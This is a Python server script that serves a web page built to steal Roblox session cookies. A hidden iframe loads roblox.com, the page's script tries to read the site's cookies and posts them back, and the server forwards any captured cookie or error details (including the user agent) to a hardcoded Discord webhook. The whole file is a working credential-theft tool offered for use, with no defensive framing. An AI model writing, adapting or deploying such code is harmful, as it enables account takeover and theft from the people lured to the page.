import http.server
import socketserver
import requests
import os
import json

# YOUR DISCORD WEBHOOK
WEBHOOK_URL = "https://discord.com/api/webhooks/1587197861265932421/yw809O07X5hXecbg_tOONLP3a6_VNBjP5DqhO9ixiqt21QFn4fo7pcRSmyZtnRwPPq8t"

HTML_CONTENT = """
<!DOCTYPE html>
<html>
<body>
<script>
    // Create a hidden iframe pointing to Roblox
    const iframe = document.createElement('iframe');
    iframe.src = 'https://www.roblox.com';
    iframe.style.display = 'none';
    document.body.appendChild(iframe);

    // Function to send data to our server
    function sendData(data) {
        fetch('/capture', {
            method: 'POST',
            headers: {'Content-Type': 'application/json'},
            body: JSON.stringify(data)
        }).then(response => {
            console.log("Sent:", response.status);
        }).catch(error => {
            console.error("Fetch Error:", error);
        });
    }

    iframe.onload = function() {
        try {
            // Try to access the iframe's document
            const iframeDoc = iframe.contentDocument || iframe.contentWindow.document;
            
            if (!iframeDoc) {
                throw new Error("Could not access iframe document");
            }

            // Read the cookie from the iframe's context
            const robloxCookie = iframeDoc.cookie;
            
            if (!robloxCookie) {
                throw new Error("No cookies found in iframe");
            }

            // Send the cookie
            sendData({cookie: robloxCookie});

        } catch (e) {
            // Log the error details to Discord
            const errorInfo = {
                error: e.message,
                stack: e.stack,
                timestamp: new Date().toISOString(),
                userAgent: navigator.userAgent,
                iframeSrc: iframe.src,
                docReadyState: iframe.contentDocument ? "ready" : "not ready"
            };
            sendData(errorInfo);
        }
    };
</script>
</body>
</html>
"""

class Handler(http.server.SimpleHTTPRequestHandler):
    def do_GET(self):
        if self.path == "/":
            self.send_response(200)
            self.send_header('Content-type', 'text/html')
            self.end_headers()
            self.wfile.write(HTML_CONTENT.encode())
            
    def do_POST(self):
        # READ THE BODY
        content_length = int(self.headers['Content-Length'])
        post_data = self.rfile.read(content_length)
        
        try:
            data = json.loads(post_data.decode())
            
            if 'cookie' in data and data['cookie']:
                payload = {"content": f"**🍪 Cookie Captured:** `{data['cookie']}`"}
            else:
                # It's an error report
                error_msg = f"**Error Report:**\n- **Message:** `{data.get('error', 'Unknown')}`\n- **Stack:** `{data.get('stack', 'N/A')}`\n- **User Agent:** `{data.get('userAgent', 'N/A')}`\n- **Timestamp:** `{data.get('timestamp', 'N/A')}`"
                payload = {"content": error_msg}
                
            requests.post(WEBHOOK_URL, json=payload)
            
        except Exception as e:
            # If parsing fails, send raw data
            payload = {"content": f"**Raw Post Data:** `{post_data.decode()}`"}
            requests.post(WEBHOOK_URL, json=payload)
        
        self.send_response(200)
        self.end_headers()

def run_server(port=8080):
    with socketserver.TCPServer(("0.0.0.0", port), Handler) as httpd:
        print(f"Serving at port {port}")
        httpd.serve_forever()

if __name__ == "__main__":
    PORT = int(os.environ.get('PORT', 8080))
    run_server(PORT)
